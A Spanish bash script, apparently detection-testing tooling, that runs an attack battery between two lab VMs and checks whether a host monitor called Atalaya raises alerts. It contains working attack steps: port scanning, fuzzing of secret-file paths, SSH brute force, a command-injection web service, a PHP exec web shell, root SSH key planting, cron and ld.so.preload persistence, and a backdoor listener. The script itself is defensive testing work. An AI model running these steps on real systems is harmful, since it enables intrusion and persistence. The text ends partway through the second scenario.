#!/usr/bin/env bash
# La batería de ataques del laboratorio (hito H3, ADR 0016).
#
#   laboratorio/ataques.sh IP_DE_LAB_DEBIAN IP_DE_LAB_UBUNTU [endurecido] [descuidado]
#
# Se lanza desde el Mac, que solo manda órdenes por SSH. Cada ataque sale de una máquina del laboratorio hacia la
# otra, por la red interna (sin internet) y solo con lo que trae el sistema: bash, ssh, curl y python3.
#
# - endurecido: lab-ubuntu ataca a lab-debian (SSH solo con clave, nftables con la regla «log», fail2ban). Escaneo,
#   fuzzing web y fuerza bruta. Después, como si el atacante ya fuera root: parar fail2ban, un usuario con sudo,
#   una clave en root, una tarea de cron y /etc/ld.so.preload.
# - descuidado: lab-debian ataca a lab-ubuntu (ufw, un usuario «victima» con contraseña débil). Escaneo, fuerza
#   bruta, la contraseña adivinada, una clave plantada, una puerta trasera y un minero, todo sin ser root.
#
# - en los dos, además, una web con un fallo que deja ejecutar órdenes (ADR 0023): es un servicio de prueba que solo
#   escucha en la propia máquina y se quita al acabar. Por ella, un .php en una carpeta de subidas propia (no hace
#   nada), una shell que se queda y probar a ser root con «su».
# - y lo mismo en un contenedor de Docker (ADR 0024), sin red y sin puertos, si la máquina tiene Docker y la imagen
#   wordpress:latest (docs/laboratorio.md, 5.4). Si no, se apunta como OMITIDO. También un .php en las subidas de otro
#   contenedor, que las guarda en un volumen.
# - y lo contrario de un ataque (ADR 0025): entrar por SSH y publicar un puerto con Docker. Tiene que dar el aviso del
#   puerto y no el de «Posible ataque en marcha».
#
# Atalaya no se toca: se espera a sus temporizadores, como en un servidor de verdad, y se mide cuánto tarda cada
# aviso. Para cada ataque se apunta su técnica de MITRE ATT&CK, lo que tiene que dar Atalaya y lo que ha dado:
#   BIEN   lo esperado (un aviso, o lo que tiene que contar el parte diario).
#   FALLO  tenía que verse y no se ha visto.
#   HUECO  un hueco conocido: Atalaya todavía no puede verlo, y no lo ha visto (sale en el informe).
#   OMITIDO  no se ha probado, y por qué.
# El resultado va a laboratorio/resultados/ (fuera de git), sin ninguna IP. Al acabar, o si se corta, se deshace
# todo lo que ha hecho la batería en las dos máquinas.
set -Eeuo pipefail

AQUI=$(cd "$(dirname "$0")" && pwd)
if [ $# -lt 2 ]; then
  echo "Uso: $0 IP_DE_LAB_DEBIAN IP_DE_LAB_UBUNTU [endurecido] [descuidado]" >&2
  exit 2
fi
DEBIAN=$1
UBUNTU=$2
shift 2
[ $# -gt 0 ] || set -- endurecido descuidado
for escenario in "$@"; do
  case $escenario in endurecido | descuidado) ;; *) echo "Escenario desconocido: $escenario" >&2; exit 2 ;; esac
done

CLAVE=~/.ssh/laboratorio_atalaya
# Corto a propósito: la ruta del socket de control de SSH no puede pasar de 104 bytes (macOS).
CONTROL=$(mktemp -d /tmp/atalaya.XXXXXX)
SSH=(ssh -i "$CLAVE" -o IdentitiesOnly=yes -o BatchMode=yes -o ConnectTimeout=10 -o ServerAliveInterval=15
  -o StrictHostKeyChecking=accept-new -o UserKnownHostsFile="$HOME/.ssh/known_hosts_laboratorio"
  -o ControlMaster=auto -o ControlPath="$CONTROL/%C" -o ControlPersist=30m)
RESULTADOS="$AQUI/resultados"
mkdir -p "$RESULTADOS"
INFORME="$RESULTADOS/$(date +%Y%m%dT%H%M%S).tsv"
MAXIMO_COLA=200    # mensajes sin enviar con los que la salida de Atalaya se llena
DEJA=40            # los que puede dejar cada escenario en una máquina
ESPERA=480         # segundos como mucho hasta un aviso (recolector cada minuto, analizador cada 2)
ESPERA_SUBIDAS=1320 # las subidas de la web se miran cada 15 minutos
ESPERA_NADA=300    # lo que se espera antes de dar por bueno que algo no sale
ESPERA_MINERO=1200 # la regla mira la carga media de 15 minutos
REPETIR=3600       # repetir_tras: antes, el freno callaría los avisos repetidos de la batería anterior
RUN=$((RANDOM % 9000 + 1000))
PUERTO=$((RANDOM % 9000 + 30000))
PUERTO_WEB=$((RANDOM % 9000 + 40000))
PUERTO_DOCKER=$((RANDOM % 9000 + 20000))
DESHACER=()        # funciones que deshacen cada escenario; se lanzan siempre al acabar
PRELOAD=""         # «sí» si /etc/ld.so.preload lo ha creado la batería

fallo() {
  echo "ERROR: $*" >&2
  exit 1
}

en() { # en IP orden...: una orden en una máquina, como el usuario lab
  local ip=$1
  shift
  "${SSH[@]}" "lab@$ip" "$@"
}

como_root() { # como_root IP [argumentos] < guion: un guion de bash como root
  local ip=$1
  shift
  en "$ip" sudo bash -s -- "$@"
}

como_atalaya() { # como_atalaya IP argumentos: ver.py como el usuario atalaya
  local ip=$1
  shift
  en "$ip" sudo setpriv --reuid=atalaya --regid=atalaya --clear-groups python3 -I - "$@" <"$AQUI/ataques/ver.py"
}

ahora_en() { en "$1" date +%s; }

contador() { # contador IP campo: un número de los contadores de hoy
  como_atalaya "$1" contadores | sed -nE "s/.*\"$2\": ([0-9]+).*/\\1/p"
}

apuntar() { # escenario id técnica ataque esperado resultado segundos evidencia
  printf '%s\t%s\t%s\t%s\t%s\t%s\t%s\t%s\n' "$@" >>"$INFORME"
  printf '  %-6s %-4s %-12s %s · %s\n' "$6" "$2" "$3" "$4" "$8"
}

esperar_aviso() { # esperar_aviso IP desde gravedad patrón: la línea del primer mensaje que encaja, o nada
  local ip=$1 desde=$2 gravedad=$3 patron=$4 limite linea
  limite=$((SECONDS + ESPERA))
  while [ "$SECONDS" -lt "$limite" ]; do
    linea=$(como_atalaya "$ip" mensajes "$desde" |
      awk -F'\t' -v g="$gravedad" -v p="$patron" '$1 == "aviso" && $2 == g && $6 ~ p { print; exit }')
    if [ -n "$linea" ]; then
      echo "$linea"
      return 0
    fi
    sleep 10
  done
  return 1
}

esperar_contador() { # esperar_contador IP campo antes mínimo: el valor nuevo cuando sube «mínimo», o nada
  local ip=$1 campo=$2 antes=$3 minimo=$4 limite valor
  limite=$((SECONDS + ESPERA))
  while [ "$SECONDS" -lt "$limite" ]; do
    valor=$(contador "$ip" "$campo")
    if [ "$((valor - antes))" -ge "$minimo" ]; then
      echo "$valor"
      return 0
    fi
    sleep 10
  done
  return 1
}

aviso() { # aviso escenario id técnica ataque IP desde gravedad patrón: apunta BIEN o FALLO
  local linea
  if linea=$(esperar_aviso "$5" "$6" "$7" "$8"); then
    IFS=$'\t' read -r _ grav _ momento _ titulo <<<"$linea"
    apuntar "$1" "$2" "$3" "$4" "aviso $7" BIEN "$((momento - $6))" "[$grav] $titulo"
  else
    apuntar "$1" "$2" "$3" "$4" "aviso $7" FALLO "-" "ningún aviso $7 en $ESPERA s"
  fi
}

ningun_aviso() { # ningun_aviso escenario id técnica ataque IP desde evidencia: apunta HUECO (o lo que salga)
  local mensajes
  sleep "$ESPERA_NADA"
  mensajes=$(como_atalaya "$5" mensajes "$6" | awk -F'\t' '$1 == "aviso" { print "[" $2 "] " $6 }' | paste -sd ';' -)
  if [ -z "$mensajes" ]; then
    apuntar "$1" "$2" "$3" "$4" "nada (hueco conocido)" HUECO "-" "$7"
  else
    apuntar "$1" "$2" "$3" "$4" "nada (hueco conocido)" BIEN "-" "ha salido: $mensajes"
  fi
}

# --- Una web con un fallo (ADR 0023) ------------------------------------------------------------------------------

abrir_web() { # abrir_web IP: un servicio de prueba, como www-data, que ejecuta lo que le piden. Solo en 127.0.0.1
  como_root "$1" "$RUN" "$PUERTO_WEB" <<'GUION'
set -e
d="/usr/local/lib/atalaya-prueba-$1"
install -d -m 755 "$d" "/var/www/atalaya-prueba-$1"
install -d -m 755 -o www-data -g www-data "/var/www/atalaya-prueba-$1/uploads"
cat >"$d/web.py" <<'WEB'
import http.server, subprocess, sys, urllib.parse
class Web(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        orden = urllib.parse.parse_qs(urllib.parse.urlsplit(self.path).query).get("c", ["true"])[0]
        subprocess.run(["sh", "-c", orden], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        self.send_response(200); self.end_headers()
http.server.HTTPServer(("127.0.0.1", int(sys.argv[1])), Web).serve_forever()
WEB
# El programa se llama como el de un servidor web de verdad: es como Atalaya sabe que el servicio es una web.
install -m 755 "$(readlink -f /usr/bin/python3)" "$d/php-fpm"
systemd-run --quiet --collect --unit="atalaya-prueba-web-$1" -p User=www-data -p RuntimeMaxSec=1h \
  "$d/php-fpm" "$d/web.py" "$2"
GUION
}

cerrar_web() { # cerrar_web IP: se puede lanzar dos veces sin romper nada
  como_root "$1" "$RUN" <<'GUION'
systemctl stop "atalaya-prueba-web-$1.service" 2>/dev/null
rm -f "/usr/local/lib/atalaya-prueba-$1/web.py" "/usr/local/lib/atalaya-prueba-$1/php-fpm"
[ ! -d "/usr/local/lib/atalaya-prueba-$1" ] || rmdir "/usr/local/lib/atalaya-prueba-$1"
rm -f "/var/www/atalaya-prueba-$1/uploads/foto.php"
[ ! -d "/var/www/atalaya-prueba-$1/uploads" ] || rmdir "/var/www/atalaya-prueba-$1/uploads"
[ ! -d "/var/www/atalaya-prueba-$1" ] || rmdir "/var/www/atalaya-prueba-$1"
true
GUION
}

por_la_web() { # por_la_web IP orden: la orden, ejecutada por la web
  en "$1" "curl -s -o /dev/null -m 10 --retry 5 --retry-connrefused -G --data-urlencode $(printf '%q' "c=$2") http://127.0.0.1:$PUERTO_WEB/"
}

web_atacada() { # web_atacada escenario IP id_shell id_su id_subidas
  local t0 t_subidas
  abrir_web "$2"
  # Un .php en las subidas (T1505.003), que no hace nada. Se deja ya, porque es lo que más tarda en verse.
  t_subidas=$(ahora_en "$2")
  por_la_web "$2" "echo '<?php echo 1;' >/var/www/atalaya-prueba-$RUN/uploads/foto.php"
  # Una shell que se queda (T1505.003): aviso crítico.
  t0=$(ahora_en "$2")
  por_la_web "$2" 'setsid sh -c "sleep 900; true" >/dev/null 2>&1 &'
  aviso "$1" "$3" T1505.003 "Una shell por un fallo de la web" "$2" "$t0" critico "Posible intruso por la web: una shell"
  # Probar a ser root (T1110.001): aviso crítico.
  t0=$(ahora_en "$2")
  por_la_web "$2" 'echo mala | su root -c id'
  aviso "$1" "$4" T1110.001 "El usuario de la web prueba su" "$2" "$t0" critico "www-data ha probado su"
  ESPERA=$ESPERA_SUBIDAS aviso "$1" "$5" T1505.003 "Un .php en las subidas de la web" "$2" "$t_subidas" critico \
    "Posible intruso por la web: un fichero PHP nuevo en las subidas"
  cerrar_web "$2"
}

cerrar_contenedor() { # cerrar_contenedor IP: se puede lanzar dos veces sin romper nada
  como_root "$1" "$RUN" <<'GUION'
if command -v docker >/dev/null; then docker rm -f -v "atalaya-prueba-$1" >/dev/null 2>&1; fi
true
GUION
}

abrir_volumen() { # abrir_volumen IP: un WordPress con su volumen. Atalaya tiene que verlo antes: lo que ya hay no avisa
  como_root "$1" "$RUN" <<'GUION'
docker image inspect wordpress:latest >/dev/null 2>&1 || exit 0
n="atalaya-prueba-$1-volumen"
docker run -d --name "$n" --network none -v "$n:/var/www/html" wordpress:latest >/dev/null
GUION
}

cerrar_volumen() { # cerrar_volumen IP: se puede lanzar dos veces sin romper nada
  como_root "$1" "$RUN" <<'GUION'
if command -v docker >/dev/null; then
  docker rm -f "atalaya-prueba-$1-volumen" >/dev/null 2>&1
  docker volume rm "atalaya-prueba-$1-volumen" >/dev/null 2>&1
fi
true
GUION
}

subir_al_volumen() { # subir_al_volumen IP: un .php en sus subidas, que no hace nada. Devuelve la hora, o nada sin Docker
  como_root "$1" "$RUN" <<'GUION'
n="atalaya-prueba-$1-volumen"
docker container inspect "$n" >/dev/null 2>&1 || exit 0
date +%s
docker exec -u www-data "$n" sh -c \
  'mkdir -p /var/www/html/wp-content/uploads && echo "<?php echo 1;" >/var/www/html/wp-content/uploads/foto.php'
GUION
}

volumen_atacado() { # volumen_atacado escenario IP id hora: el aviso del .php, con el nombre del contenedor (ADR 0024)
  local que="Un .php en las subidas de una web en Docker"
  if [ -z "$4" ]; then
    apuntar "$1" "$3" T1505.003 "$que" "aviso critico" OMITIDO "-" "sin Docker, o sin la imagen wordpress:latest"
    return
  fi
  ESPERA=$ESPERA_SUBIDAS aviso "$1" "$3" T1505.003 "$que" "$2" "$4" critico \
    "un fichero PHP nuevo en las subidas del contenedor atalaya-prueba-$RUN-volumen"
  cerrar_volumen "$2"
}

contenedor_atacado() { # contenedor_atacado escenario IP id: una shell por un fallo de una web en Docker (ADR 0024)
  local t0 que="Una shell por un fallo de una web en Docker"
  if ! como_root "$2" <<<'docker image inspect wordpress:latest >/dev/null 2>&1'; then
    apuntar "$1" "$3" T1505.003 "$que" "aviso critico" OMITIDO "-" "sin Docker, o sin la imagen wordpress:latest"
    return
  fi
  t0=$(ahora_en "$2")
  como_root "$2" "$RUN" <<'GUION'
set -e
n="atalaya-prueba-$1"
docker run -d --name "$n" --network none wordpress:latest >/dev/null
for _ in $(seq 1 30); do
  if docker exec "$n" curl -s -o /dev/null -m 2 http://127.0.0.1/license.txt; then break; fi
  sleep 1
done
echo '<?php exec($_GET["c"]." >/dev/null 2>&1 &");' | docker exec -i "$n" sh -c 'cat >/var/www/html/fallo.php'
# Si falla, no hay shell: el aviso no saldrá y se apuntará FALLO, sin cortar la batería.
docker exec "$n" curl -s -o /dev/null -m 10 -G --data-urlencode 'c=setsid sh -c "sleep 900; true"' \
  http://127.0.0.1/fallo.php || true
GUION
  aviso "$1" "$3" T1505.003 "$que" "$2" "$t0" critico \
    "Posible intruso por la web: una shell dentro del contenedor atalaya-prueba-$RUN"
  cerrar_contenedor "$2"
}

despliegue() { # despliegue escenario IP id: entrar por SSH y publicar un puerto con Docker no es un ataque (ADR 0025)
  local t0 entrada linea momento titulo critico que="Desplegar un contenedor con un puerto (no es un ataque)"
  if ! como_root "$2" <<<'docker image inspect wordpress:latest >/dev/null 2>&1'; then
    apuntar "$1" "$3" - "$que" "aviso urgente, sin cadena" OMITIDO "-" "sin Docker, o sin la imagen wordpress:latest"
    return
  fi
  t0=$(ahora_en "$2")
  # Con una conexión nueva: sin una entrada reciente no podría haber cadena, y la prueba no diría nada. En ssh manda la
  # primera opción: va delante del ControlPath de SSH.
  ssh -o ControlPath=none "${SSH[@]:1}" "lab@$2" \
    "sudo docker run -d --name atalaya-prueba-$RUN -p $PUERTO_DOCKER:80 wordpress:latest >/dev/null"
  if ! linea=$(esperar_aviso "$2" "$t0" urgente "Docker ha publicado el puerto tcp $PUERTO_DOCKER"); then
    apuntar "$1" "$3" - "$que" "aviso urgente, sin cadena" FALLO "-" "ningún aviso del puerto en $ESPERA s"
  else
    IFS=$'\t' read -r _ _ _ momento _ titulo <<<"$linea"
    sleep 130 # otra pasada entera: la cadena puede llegar con la foto siguiente
    critico=$(como_atalaya "$2" mensajes "$t0" | awk -F'\t' '$1 == "aviso" && $3 ~ /^cadena/ { print $6; exit }')
    entrada=$(contador "$2" ultima_entrada)
    if [ "${entrada:-0}" -lt "$t0" ]; then
      apuntar "$1" "$3" - "$que" "aviso urgente, sin cadena" FALLO "-" "Atalaya no ha visto la entrada: no prueba nada"
    elif [ -z "$critico" ]; then
      apuntar "$1" "$3" - "$que" "aviso urgente, sin cadena" BIEN "$((momento - t0))" "[urgente] $titulo"
    else
      apuntar "$1" "$3" - "$que" "aviso urgente, sin cadena" FALLO "-" "ha salido: $critico"
    fi
  fi
  cerrar_contenedor "$2"
}

limpiar() {
  local funcion
  set +e
  # ${a[@]+...}: con «set -u», el bash 3.2 del Mac da error con una lista vacía.
  for funcion in ${DESHACER[@]+"${DESHACER[@]}"}; do
    echo "== Deshaciendo el escenario: $funcion"
    "$funcion"
  done
  for ip in "$DEBIAN" "$UBUNTU"; do "${SSH[@]}" -O exit "lab@$ip" 2>/dev/null; done
  rm -rf "$CONTROL"
}
trap limpiar EXIT

comprobar_maquina() { # comprobar_maquina IP nombre
  local nombre
  nombre=$(en "$1" hostname)
  [ "$nombre" = "$2" ] || fallo "$1 es $nombre, no $2"
  en "$1" systemctl is-active --quiet atalaya-recoger.timer atalaya-sistema.timer atalaya-procesos.timer atalaya-analizar.timer ||
    fallo "$2: los temporizadores de Atalaya no están en marcha"
}

comprobar_cola() { # comprobar_cola IP nombre escenarios: que quepan los avisos de toda la batería, antes de empezarla
  local pendientes
  pendientes=$(en "$1" sudo find /var/lib/atalaya/salida -maxdepth 1 -name 'aviso-*' | wc -l)
  [ "$((pendientes + DEJA * $3))" -lt "$MAXIMO_COLA" ] ||
    fallo "$2: $pendientes mensajes sin enviar. Con los de la batería, la salida se puede llenar ($MAXIMO_COLA)"
}

ultima_vez() { # ultima_vez escenario: que no se repita antes de repetir_tras
  local marca="$RESULTADOS/.ultima-$1" antes
  if [ -f "$marca" ] && [ -z "${FORZAR:-}" ]; then
    antes=$(cat "$marca")
    [ "$(($(date +%s) - antes))" -ge "$REPETIR" ] ||
      fallo "el escenario $1 se lanzó hace menos de $REPETIR s: el freno callaría avisos (FORZAR=1 para lanzarlo)"
  fi
  date +%s >"$marca"
}

# --- endurecido: lab-ubuntu ataca a lab-debian --------------------------------------------------------------------

deshacer_endurecido() { # todo lo de la batería en lab-debian; se puede lanzar dos veces sin romper nada
  cerrar_web "$DEBIAN"
  cerrar_contenedor "$DEBIAN"
  cerrar_volumen "$DEBIAN"
  como_root "$DEBIAN" "$RUN" "${PRELOAD:-no}" <<'GUION'
systemctl start fail2ban
fail2ban-client unban --all >/dev/null 2>&1
userdel -r "soporte$1" 2>/dev/null
f=/root/.ssh/authorized_keys
if [ -f "$f" ]; then
  sed -i "/ atalaya-prueba-$1\$/d" "$f"
  [ -s "$f" ] || rm -f "$f"
fi
rm -f "/etc/cron.d/actualizar-$1"
[ "$2" != sí ] || rm -f /etc/ld.so.preload
true
GUION
}

endurecido() {
  local obj=$DEBIAN atq=$UBUNTU e=endurecido t0 t_volumen antes visto valor fallos_antes
  echo "== Escenario endurecido: lab-ubuntu ataca a lab-debian"
  comprobar_maquina "$obj" lab-debian
  comprobar_maquina "$atq" lab-ubuntu
  [[ $(en "$obj" sudo nft list chain inet filter input) == *'log prefix "atalaya: "'* ]] ||
    fallo "lab-debian no tiene la regla log de nftables (ADR 0010; ver laboratorio/debian.yaml)"
  en "$obj" sudo test ! -e /etc/ld.so.preload || fallo "lab-debian ya tiene /etc/ld.so.preload"
  ultima_vez "$e"
  DESHACER+=(deshacer_endurecido)

  # Para D14: entre esto y el ataque pasan más de 15 minutos, y Atalaya ya conoce el volumen.
  abrir_volumen "$obj"

  # D13. Un despliegue con Docker (ADR 0025). El primero: después habrá pasos de ataques de verdad.
  despliegue $e "$obj" D13

  # D1. Escaneo de puertos (T1046): la regla log de nftables apunta lo que se tira; cuenta en el parte.
  antes=$(contador "$obj" paquetes)
  t0=$(ahora_en "$obj")
  visto=$(en "$atq" bash -s -- "$obj" <<'GUION'
for p in 21 23 25 53 110 111 135 139 143 443 445 993 995 1433 1521 2049 2375 3306 3389 5432 5900 6379 8080 8443 9200 11211 27017; do
  timeout 0.5 bash -c "</dev/tcp/$1/$p" 2>/dev/null && printf '%s ' "$p"
done
true
GUION
  )
  if valor=$(esperar_contador "$obj" paquetes "$antes" 10); then
    apuntar $e D1 T1046 "Escaneo de 27 puertos TCP" "parte: paquetes" BIEN "-" \
      "$((valor - antes)) paquetes al parte; abiertos para el atacante: ${visto:-ninguno de esos}"
  else
    apuntar $e D1 T1046 "Escaneo de 27 puertos TCP" "parte: paquetes" FALLO "-" "el parte no cuenta los paquetes"
  fi

  # D2. Fuzzing web (T1595.003): Atalaya todavía no lee los registros de nginx.
  t0=$(ahora_en "$obj")
  visto=$(en "$atq" bash -s -- "$obj" <<'GUION'
for r in .env .git/config .git/HEAD wp-login.php wp-admin/ admin/ administrator/ phpmyadmin/ pma/ backup.zip \
  backup.sql db.sql dump.sql config.php config.json .htaccess .htpasswd server-status .DS_Store id_rsa .ssh/id_rsa \
  .aws/credentials api/ api/v1/users login.php xmlrpc.php cgi-bin/ shell.php .bash_history composer.json \
  package.json .npmrc web.config info.php test.php robots.txt sitemap.xml; do
  codigo=$(curl -s -o /dev/null -m 3 -w '%{http_code}' "http://$1/$r")
  [ "$codigo" = 404 ] || printf '%s /%s; ' "$codigo" "$r"
done
true
GUION
  )
  ningun_aviso $e D2 T1595.003 "Fuzzing web de 38 rutas" "$obj" "$t0" "el atacante ha encontrado: ${visto:-nada}"

  # D3. Fuerza bruta por SSH con usuarios inventados (T1110.001): fail2ban banea; cuenta en el parte.
  antes=$(contador "$obj" baneos)
  fallos_antes=$(contador "$obj" inexistentes)
  visto=$(en "$atq" bash -s -- "$obj" <<'GUION'
for u in admin test oracle ubuntu pi git postgres deploy support guest; do
  timeout 10 ssh -o BatchMode=yes -o PubkeyAuthentication=no -o PreferredAuthentications=password \
    -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=QUIET -o ConnectTimeout=5 \
    "$u@$1" true </dev/null || true
done
if timeout 5 bash -c "</dev/tcp/$1/22" 2>/dev/null; then echo "el 22 sigue abierto"; else echo "fail2ban le ha cortado el 22"; fi
GUION
  )
  if valor=$(esperar_contador "$obj" baneos "$antes" 1); then
    apuntar $e D3 T1110.001 "Fuerza bruta SSH, 10 usuarios inventados" "parte: fallos y baneo" BIEN "-" \
      "$(($(contador "$obj" inexistentes) - fallos_antes)) intentos con usuarios inexistentes y $((valor - antes)) baneo al parte; $visto"
  else
    apuntar $e D3 T1110.001 "Fuerza bruta SSH, 10 usuarios inventados" "parte: fallos y baneo" FALLO "-" "$visto"
  fi
  como_root "$obj" <<<'fail2ban-client unban --all >/dev/null'

  # D9 a D11. Entrar por la web (ADR 0023). Antes que lo demás: después, el atacante ya es root.
  web_atacada $e "$obj" D9 D10 D11
  # D12 y D14. Lo mismo, con la web en un contenedor (ADR 0024).
  t_volumen=$(subir_al_volumen "$obj")
  contenedor_atacado $e "$obj" D12
  volumen_atacado $e "$obj" D14 "$t_volumen"

  # D4. Parar fail2ban (T1562.001): aviso urgente. Se vuelve a arrancar después del aviso.
  t0=$(ahora_en "$obj")
  como_root "$obj" <<<'systemctl stop fail2ban'
  aviso $e D4 T1562.001 "Parar fail2ban" "$obj" "$t0" urgente "fail2ban se ha parado"
  como_root "$obj" <<<'systemctl start fail2ban'

  # D5. Usuario nuevo con sudo (T1136.001): aviso crítico.
  t0=$(ahora_en "$obj")
  # shellcheck disable=SC2016 # $1 es del guion remoto
  como_root "$obj" "soporte$RUN" <<<'useradd -m -s /bin/bash -G sudo "$1"'
  aviso $e D5 T1136.001 "Usuario nuevo con sudo" "$obj" "$t0" critico "Usuario nuevo: soporte$RUN"

  # D6. Clave de SSH nueva para root (T1098.004): aviso crítico.
  t0=$(ahora_en "$obj")
  como_root "$obj" "$RUN" <<'GUION'
install -d -m 700 /root/.ssh
d=$(mktemp -d)
ssh-keygen -q -t ed25519 -N "" -C "atalaya-prueba-$1" -f "$d/clave"
cat "$d/clave.pub" >>/root/.ssh/authorized_keys
chmod 600 /root/.ssh/authorized_keys
rm -rf "$d"
GUION
  # «Clave de SSH nueva de root» si no tenía authorized_keys; «Han cambiado las claves de SSH de root» si ya lo tenía.
  aviso $e D6 T1098.004 "Clave de SSH nueva para root" "$obj" "$t0" critico "(Clave de SSH nueva|Han cambiado las claves de SSH) de root"

  # D7. Tarea de cron nueva (T1053.003): aviso crítico (ADR 0017).
  t0=$(ahora_en "$obj")
  # shellcheck disable=SC2016 # $1 es del guion remoto
  como_root "$obj" "$RUN" <<<'printf "# Prueba de Atalaya (laboratorio): no hace nada.\n" >"/etc/cron.d/actualizar-$1"'
  aviso $e D7 T1053.003 "Tarea de cron nueva" "$obj" "$t0" critico "/etc/cron.d/actualizar-$RUN"

  # D8. /etc/ld.so.preload (T1574.006): aviso crítico. Vacío: no carga nada, pero aparece.
  t0=$(ahora_en "$obj")
  PRELOAD=sí
  como_root "$obj" <<<': >/etc/ld.so.preload'
  aviso $e D8 T1574.006 "/etc/ld.so.preload nuevo" "$obj" "$t0" critico "/etc/ld.so.preload"
}

# --- descuidado: lab-debian ataca a lab-ubuntu --------------------------------------------------------------------

con_clave() { # con_clave IP_ATACANTE IP_OBJETIVO orden: una orden como victima, con la clave plantada
  # La orden va protegida con %q: si no, la partiría y la ejecutaría el shell de la máquina atacante.
  en "$1" ssh -i "atalaya-prueba-$RUN/clave" -o IdentitiesOnly=yes -o BatchMode=yes -o StrictHostKeyChecking=no \
    -o UserKnownHostsFile=/dev/null -o LogLevel=QUIET "victima@$2" "$(printf '%q' "$3")"
}

deshacer_descuidado() { # todo lo de la batería en lab-ubuntu y en lab-debian
  cerrar_web "$UBUNTU"
  cerrar_contenedor "$UBUNTU"
  cerrar_volumen "$UBUNTU"
  como_root "$UBUNTU" "$RUN" <<'GUION'
pkill -u victima
fail2ban-client unban --all >/dev/null 2>&1
f=~victima/.ssh/authorized_keys
if [ -f "$f" ]; then
  sed -i "/ atalaya-prueba-$1\$/d" "$f"
  [ -s "$f" ] || rm -f "$f"
fi
true
GUION
  en "$DEBIAN" rm -rf "atalaya-prueba-$RUN"
}

descuidado() {
  local obj=$UBUNTU atq=$DEBIAN e=descuidado t0 t_volumen antes visto fallos_antes valor
  echo "== Escenario descuidado: lab-debian ataca a lab-ubuntu"
  comprobar_maquina "$obj" lab-ubuntu
  comprobar_maquina "$atq" lab-debian
  ultima_vez "$e"
  DESHACER+=(deshacer_descuidado)

  # Para U12: entre esto y el ataque pasan más de 15 minutos, y Atalaya ya conoce el volumen.
  abrir_volumen "$obj"

  # U11. Un despliegue con Docker (ADR 0025). El primero: después habrá pasos de ataques de verdad.
  despliegue $e "$obj" U11

  # U1. Escaneo de puertos (T1046): ufw los apunta con «[UFW BLOCK]», que la fuente de nftables no admite.
  antes=$(contador "$obj" paquetes)
  t0=$(ahora_en "$obj")
  en "$atq" bash -s -- "$obj" >/dev/null <<'GUION'
for p in 21 23 25 53 110 111 135 139 143 443 445 993 995 1433 1521 2049 2375 3306 3389 5432 5900 6379 8080 8443 9200 11211 27017; do
  timeout 0.5 bash -c "</dev/tcp/$1/$p" 2>/dev/null || true
done
GUION
  sleep "$ESPERA_NADA"
  valor=$(contador "$obj" paquetes)
  if [ "$valor" -eq "$antes" ]; then
    apuntar $e U1 T1046 "Escaneo de 27 puertos TCP" "nada (hueco conocido)" HUECO "-" \
      "ufw los apunta como [UFW BLOCK]; no hay entrada de nftables que los lea"
  else
    apuntar $e U1 T1046 "Escaneo de 27 puertos TCP" "nada (hueco conocido)" BIEN "-" "$((valor - antes)) paquetes al parte"
  fi

  # Lo que usa el atacante: un guion que da la contraseña a ssh y su clave para quedarse.
  en "$atq" bash -s -- "$RUN" <<'GUION'
d="atalaya-prueba-$1"
install -d -m 700 "$d"
printf '#!/bin/sh\nprintf "%%s\\n" "$CONTRASENA"\n' >"$d/da-contrasena"
chmod 700 "$d/da-contrasena"
ssh-keygen -q -t ed25519 -N "" -C "atalaya-prueba-$1" -f "$d/clave"
GUION
  # shellcheck disable=SC2016 # el guion corre en la máquina atacante, con sus argumentos
  local probar='d="atalaya-prueba-$1"; objetivo=$2; shift 2
for c in "$@"; do
  if CONTRASENA=$c SSH_ASKPASS="$PWD/$d/da-contrasena" SSH_ASKPASS_REQUIRE=force DISPLAY=: timeout 15 ssh \
    -o PubkeyAuthentication=no -o PreferredAuthentications=password -o NumberOfPasswordPrompts=1 \
    -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=QUIET -o ConnectTimeout=5 \
    "victima@$objetivo" "${ORDEN:-true}" <"${ENTRADA:-/dev/null}"; then echo "acierta"; exit 0; fi
done
echo "no acierta"'

  # U2. Fuerza bruta ruidosa de la contraseña (T1110.001): fail2ban banea; cuenta en el parte.
  antes=$(contador "$obj" baneos)
  fallos_antes=$(contador "$obj" ssh_fallos)
  visto=$(en "$atq" bash -c "$(printf '%q' "$probar")" _ "$RUN" "$obj" 123456 password qwerty admin123 victima \
    letmein 000000 abc123 2>/dev/null || true)
  if valor=$(esperar_contador "$obj" baneos "$antes" 1); then
    apuntar $e U2 T1110.001 "Fuerza bruta de la contraseña de victima" "parte: fallos y baneo" BIEN "-" \
      "$(($(contador "$obj" ssh_fallos) - fallos_antes)) fallos y $((valor - antes)) baneo al parte; el atacante: $visto"
  else
    apuntar $e U2 T1110.001 "Fuerza bruta de la contraseña de victima" "parte: fallos y baneo" FALLO "-" "$visto"
  fi
  como_root "$obj" <<<'fail2ban-client unban --all >/dev/null' # el atacante vuelve con otra IP

  # U3. La contraseña, adivinada al tercer intento (T1078.003): aviso crítico (entra con contraseña).
  t0=$(ahora_en "$obj")
  visto=$(en "$atq" bash -c "$(printf '%q' "$probar")" _ "$RUN" "$obj" 123456 victima2026 verano2026 2>/dev/null || true)
  aviso $e U3 T1078.003 "Contraseña de victima adivinada ($visto)" "$obj" "$t0" critico "Entrada por SSH de victima"

  # U4. Se queda con una clave suya (T1098.004): aviso crítico.
  t0=$(ahora_en "$obj")
  # shellcheck disable=SC2016 # ~ se expande en la máquina objetivo, como victima
  en "$atq" "ORDEN='umask 077; mkdir -p ~/.ssh; cat >>~/.ssh/authorized_keys' ENTRADA=atalaya-prueba-$RUN/clave.pub" \
    "bash -c $(printf '%q' "$probar") _ $RUN $obj verano2026" >/dev/null || true
  aviso $e U4 T1098.004 "Clave de SSH plantada en victima" "$obj" "$t0" critico "(Clave de SSH nueva|Han cambiado las claves de SSH) de victima"

  # U5. Puerta trasera a la escucha (T1571): aviso urgente. Entra con la clave plantada: eso solo va al parte.
  t0=$(ahora_en "$obj")
  con_clave "$atq" "$obj" "setsid nohup python3 -m http.server $PUERTO --bind 0.0.0.0 >/dev/null 2>&1 </dev/null &"
  aviso $e U5 T1571 "Puerta trasera en tcp $PUERTO" "$obj" "$t0" urgente "Puerto nuevo a la escucha: tcp $PUERTO"

  # U7 a U9. Entrar por la web (ADR 0023).
